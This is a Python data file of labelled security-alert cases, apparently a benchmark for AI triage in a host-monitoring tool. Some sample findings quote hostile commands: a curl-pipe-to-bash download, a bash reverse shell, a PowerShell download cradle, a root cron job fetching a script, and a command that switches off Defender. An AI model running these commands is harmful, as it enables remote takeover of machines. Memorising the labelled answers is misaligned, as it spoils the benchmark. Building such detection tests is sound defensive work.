"""Labelled findings for the AI benchmark (`ai_benchmark.py --dataset findings`), 2026-12-22.

The URL benchmark only measures one thing the panel never sees in practice. These cases are written the way SwarmSentinel's
own sensors word their findings (copied from real findings on a test hub, with names, addresses and paths changed), so a model
is scored on the job it actually does: sign-ins, processes, connections, listening ports, file and start-up changes, Windows
security settings and events, crashes and remote-desktop access.

How the expected answer was chosen: what a careful analyst would say from THIS evidence alone, because the panel sees nothing
else (production sends title, type, severity, indicator, description and the detecting sensor).
  malicious   the evidence itself shows an attack or a compromise
  suspicious  it could be either; a person has to look (a missing protection, an exposed remote-access tool, a change that
              may be an update, an unexplained connection)
  benign      expected behaviour or a non-security problem (a crash, a full disk, a typo at a password prompt)

`label` feeds the existing two-class scoring: 1 for malicious, 0 for benign, None for suspicious (those count only in the
three-way table per area). Public addresses are from the documentation ranges (RFC 5737); local ones are masked the way the
sensors mask them. Nothing here is fetched, run or contacted: the text is only shown to the models.
"""

AREAS = ('sign-in', 'process', 'outbound', 'listener', 'files', 'windows-protection', 'windows-events', 'stability',
         'remote-desktop')

# (area, expected answer, type, severity, sensor, indicator, description)
_CASES = (
    # ── sign-in ───────────────────────────────────────────────────────────────────────────────────────────────────
    ('sign-in', 'malicious', 'ssh-bruteforce', 'high', 'AuthLogAgent', '203.0.113.45',
     'Brute-force login attempt: 214 failed SSH passwords for root, admin and ubuntu from 203.0.113.45 in 10 minutes'),
    ('sign-in', 'malicious', 'login-after-bruteforce', 'critical', 'AuthLogAgent', '198.51.100.23',
     'Successful SSH login as root from 198.51.100.23 right after 57 failed passwords from the same address'),
    ('sign-in', 'malicious', 'privilege-escalation', 'high', 'AuthLogAgent', 'www-data',
     'sudo used by user www-data to run: curl -s http://203.0.113.9/x.sh | bash'),
    ('sign-in', 'suspicious', 'new-admin-user', 'high', 'AuthLogAgent', 'backup2',
     'New user account created: backup2 (uid 1002), added to group sudo'),
    ('sign-in', 'benign', 'failed-sudo', 'medium', 'AuthLogAgent', 'alice',
     '3 failed sudo password attempts for user alice at the local console, then a successful one'),
    ('sign-in', 'benign', 'ssh-login', 'medium', 'AuthLogAgent', '192.168.xxx.xxx',
     'SSH login for user deploy with a key from 192.168.xxx.xxx (first login from this address on the local network)'),
    ('sign-in', 'malicious', 'failed-logins', 'high', 'WinLoginAgent', '203.0.113.50',
     '15 failed Windows logins (event 4625) for Administrator over the network from 203.0.113.50 in 2 minutes'),
    ('sign-in', 'benign', 'failed-logins', 'medium', 'WinLoginAgent', 'this PC',
     '2 failed Windows logins at the lock screen for the usual user, followed by a successful one'),

    # ── process ───────────────────────────────────────────────────────────────────────────────────────────────────
    ('process', 'malicious', 'reverse-shell', 'critical', 'ProcessMonitorAgent', 'bash (process 31337)',
     'bash -i >& /dev/tcp/203.0.113.77/4444 0>&1 : an interactive shell connected to a network socket (reverse shell)'),
    ('process', 'malicious', 'crypto-miner', 'high', 'ProcessMonitorAgent', 'xmrig (process 2210)',
     'xmrig running as user www-data, using 780% CPU, connected to pool.supportxmr.com:443'),
    ('process', 'malicious', 'suspicious-process', 'high', 'WinProcessAgent', 'powershell.exe (process 9120)',
     "powershell.exe is PowerShell running a hidden encoded command; decoded: IEX (New-Object Net.WebClient)"
     ".DownloadString('http://198.51.100.14/a.ps1')"),
    ('process', 'suspicious', 'suspicious-process', 'medium', 'WinProcessAgent', 'powershell.exe (process 28484)',
     'powershell.exe is PowerShell running a hidden encoded command'),
    ('process', 'malicious', 'deleted-binary', 'high', 'ProcessMonitorAgent', '/tmp/.X11-unix/.x/kworkerd',
     'Process /tmp/.X11-unix/.x/kworkerd is running from a deleted file and has an outbound connection to 203.0.113.200:6667'),
    ('process', 'benign', 'suspicious-process', 'medium', 'ProcessMonitorAgent', 'nc (process 4410)',
     'nc (netcat) run by user alice: nc -zv 192.168.xxx.xxx 22 (a port check; exited after 1 second)'),
    ('process', 'benign', 'high-resource-use', 'medium', 'ProcessMonitorAgent', 'ollama (process 173)',
     'ollama runner using 95% of the GPU and 6 GB of memory for 40 minutes'),
    ('process', 'suspicious', 'suspicious-process', 'medium', 'ProcessMonitorAgent', 'python3 (process 5012)',
     'python3 -m http.server 8000 serving the folder /home/USER from a terminal, reachable from the network'),

    # ── outbound connections ──────────────────────────────────────────────────────────────────────────────────────
    ('outbound', 'malicious', 'c2-beacon', 'high', 'SocketWatchAgent', '203.0.113.66:4444',
     'Outbound connection to 203.0.113.66:4444 from /tmp/upd (a program in /tmp), repeated every 60 seconds'),
    ('outbound', 'suspicious', 'c2-beacon', 'high', 'SocketWatchAgent', '198.51.100.140:8888',
     'Suspicious outbound connection to 198.51.100.140:8888 — possible C2 channel'),
    ('outbound', 'malicious', 'known-bad-address', 'critical', 'SocketWatchAgent', '198.51.100.5:443',
     'Connection to 198.51.100.5:443, an address on the abuse.ch Feodo Tracker botnet C2 list (program: rundll32.exe)'),
    ('outbound', 'benign', 'c2-beacon', 'medium', 'SocketWatchAgent', '203.0.113.30:27036',
     'Suspicious outbound connection to 203.0.113.30:27036 (program: steam, the game launcher)'),
    ('outbound', 'benign', 'unusual-port', 'medium', 'SocketWatchAgent', '203.0.113.80:853',
     'Outbound connection to 203.0.113.80:853 (DNS over TLS) from systemd-resolved'),
    ('outbound', 'malicious', 'dns-tunnel', 'high', 'SyslogAgent', 'xj3k9q.top',
     'DNS queries for 300 random-looking subdomains of xj3k9q.top in 5 minutes from this host (possible DNS tunnelling)'),

    # ── listening ports ───────────────────────────────────────────────────────────────────────────────────────────
    ('listener', 'suspicious', 'unexpected-listener', 'medium', 'SocketWatchAgent', 'localhost:21118',
     'New unexpected listening port detected: 21118 (reachable from the network, program: rustdesk)'),
    ('listener', 'malicious', 'unexpected-listener', 'high', 'SocketWatchAgent', 'localhost:4444',
     'New unexpected listening port detected: 4444 (reachable from the network, program: /dev/shm/.s)'),
    ('listener', 'benign', 'unexpected-listener', 'medium', 'SocketWatchAgent', 'localhost:631',
     'New unexpected listening port detected: 631 (only this machine, program: cupsd)'),
    ('listener', 'benign', 'unexpected-listener', 'medium', 'SocketWatchAgent', 'localhost:11434',
     'New unexpected listening port detected: 11434 (only this machine, program: ollama)'),
    ('listener', 'suspicious', 'unexpected-listener', 'medium', 'WinPortAgent', 'this PC:3389',
     'New unexpected listening port detected: 3389 (reachable from the network, program: svchost.exe, service TermService)'),
    ('listener', 'malicious', 'unexpected-listener', 'high', 'SocketWatchAgent', 'localhost:31337',
     'New unexpected listening port detected: 31337 (reachable from the network, program: python3 /var/www/html/uploads/shell.py)'),

    # ── files and start-up locations ──────────────────────────────────────────────────────────────────────────────
    ('files', 'malicious', 'file-modification', 'critical', 'HostHealthAgent', '/etc/passwd',
     "Critical file /etc/passwd changed: new user 'sysupd' with uid 0"),
    ('files', 'suspicious', 'file-modification', 'high', 'HostHealthAgent', '/home/USER/SwarmSentinel/backend/app.py',
     'Critical file /home/USER/SwarmSentinel/backend/app.py: mode and contents changed while the agent was not running'),
    ('files', 'benign', 'file-modification', 'medium', 'HostHealthAgent', '/etc/hosts',
     'Critical file /etc/hosts changed: one line added: 192.168.xxx.xxx nas.local'),
    ('files', 'suspicious', 'persistence-change', 'medium', 'HostHealthAgent',
     '/etc/systemd/system/swarmsentinel.service.d/10-bind-all.conf',
     'New file in a start-up location (/etc/systemd/system): /etc/systemd/system/swarmsentinel.service.d/10-bind-all.conf'),
    ('files', 'malicious', 'persistence-change', 'high', 'HostHealthAgent', '/etc/cron.d/.sysupdate',
     "New file in a start-up location (/etc/cron.d): /etc/cron.d/.sysupdate running '* * * * * root curl -fsSL "
     "http://203.0.113.9/u | sh'"),
    ('files', 'benign', 'disk-full', 'medium', 'HostHealthAgent', '/',
     'Disk / is 93% full (4.1 GB left)'),
    ('files', 'suspicious', 'service-stopped', 'high', 'HostHealthAgent', 'ufw',
     'Critical service ufw stopped and the firewall rules were flushed (0 rules left) at 03:12'),
    ('files', 'benign', 'service-stopped', 'medium', 'HostHealthAgent', 'cups',
     'Critical service cups stopped'),

    # ── Windows protection settings ───────────────────────────────────────────────────────────────────────────────
    ('windows-protection', 'suspicious', 'ransomware-protection-off', 'high', 'WinDefenderAgent', 'Controlled folder access',
     "Windows' ransomware protection (controlled folder access) is off; turn it on in Windows Security, Virus & threat protection"),
    ('windows-protection', 'malicious', 'defender-disabled', 'critical', 'WinDefenderAgent', 'Real-time protection',
     'Microsoft Defender real-time protection was turned off by powershell.exe (Set-MpPreference '
     '-DisableRealtimeMonitoring $true) at 02:47'),
    ('windows-protection', 'malicious', 'defender-exclusion', 'high', 'WinDefenderAgent', 'C:\\Users\\Public\\',
     'A Microsoft Defender exclusion was added for C:\\Users\\Public\\ by an unknown process'),
    ('windows-protection', 'suspicious', 'malware-blocked', 'high', 'WinDefenderAgent', 'Trojan:Win32/Wacatac.B!ml',
     'Microsoft Defender quarantined Trojan:Win32/Wacatac.B!ml in C:\\Users\\USER\\Downloads\\setup_crack.exe'),
    ('windows-protection', 'benign', 'signatures-old', 'low', 'WinDefenderAgent', 'Security intelligence',
     'Microsoft Defender security intelligence is 2 days old'),

    # ── Windows events ────────────────────────────────────────────────────────────────────────────────────────────
    ('windows-events', 'malicious', 'log-cleared', 'critical', 'WinEventAgent', 'Security log',
     'The Windows Security event log was cleared (event 1102) by user Administrator'),
    ('windows-events', 'suspicious', 'suspicious-script', 'high', 'WinEventAgent', 'PowerShell',
     'Windows flagged 4 PowerShell script(s) as suspicious'),
    ('windows-events', 'suspicious', 'new-service', 'low', 'WinEventAgent', 'service ScreenMeet.Support',
     'A new Windows service was installed: ScreenMeet.Support'),
    ('windows-events', 'benign', 'new-service', 'low', 'WinEventAgent', 'service NVDisplay.ContainerLocalSystem',
     'A new Windows service was installed: NVIDIA Display Container LS'),
    ('windows-events', 'malicious', 'new-service', 'high', 'WinEventAgent', 'service WinUpdateSvc',
     'A new Windows service was installed: WinUpdateSvc, running C:\\Users\\Public\\svc.exe'),

    # ── stability (not attacks) ───────────────────────────────────────────────────────────────────────────────────
    ('stability', 'benign', 'system-crash', 'medium', 'WinStabilityAgent', 'this PC',
     'Windows crashed with a blue screen: bug check 0x1A (MEMORY_MANAGEMENT)'),
    ('stability', 'benign', 'unexpected-shutdown', 'medium', 'WinStabilityAgent', 'this PC',
     'Windows restarted without shutting down cleanly (power loss, a freeze or a forced reset)'),
    ('stability', 'benign', 'repeated-crashes', 'high', 'WinStabilityAgent', 'this PC',
     '3 blue-screen crashes in the last day: look for a faulty driver, memory or other hardware'),
    ('stability', 'benign', 'oom-kill', 'medium', 'SyslogAgent', 'chrome (process 4412)',
     'The out-of-memory killer stopped process chrome (pid 4412)'),

    # ── remote desktop (RustDesk) ─────────────────────────────────────────────────────────────────────────────────
    ('remote-desktop', 'malicious', 'rustdesk-lockout', 'high', 'RustDeskAgent', '198.51.100.77',
     'RustDesk locked out remote access after 30 wrong passwords from 198.51.100.77'),
    ('remote-desktop', 'benign', 'rustdesk-sign-in', 'info', 'RustDeskAgent', 'Tailscale address',
     'RustDesk sign-in from a Tailscale address on this network: ID 123456789 (laptop), permanent password, remote desktop session'),
    ('remote-desktop', 'suspicious', 'rustdesk-failed-attempts', 'medium', 'RustDeskAgent', '203.0.113.12',
     '3 RustDesk connections from 203.0.113.12 ended without signing in within 10 minutes'),
    ('remote-desktop', 'malicious', 'rustdesk-outside-range', 'high', 'RustDeskAgent', '198.51.100.200',
     'RustDesk connection from 198.51.100.200 (outside the allowed networks) signed in and transferred '
     'C:\\Users\\USER\\Documents (412 files) out of this PC'),
)

_LABEL = {'malicious': 1, 'benign': 0, 'suspicious': None}


def items():
    """The cases as benchmark items. `half` alternates within each (area, expected answer) so both halves of the held-out
    test see every kind. `url` is the indicator, shown in reports; `finding` is what the sensor reported."""
    out, seen = [], {}
    for n, (area, expect, typ, sev, sensor, indicator, description) in enumerate(_CASES):
        key = (area, expect)
        out.append({'id': f'f{n:02d}', 'url': indicator, 'label': _LABEL[expect], 'expect': expect, 'area': area,
                    'group': f'{area}/{expect}', 'tags': typ, 'half': seen.get(key, 0) % 2,
                    'finding': {'type': typ, 'severity': sev, 'detected_by': sensor, 'url': indicator,
                                'description': description}})
        seen[key] = seen.get(key, 0) + 1
    return out
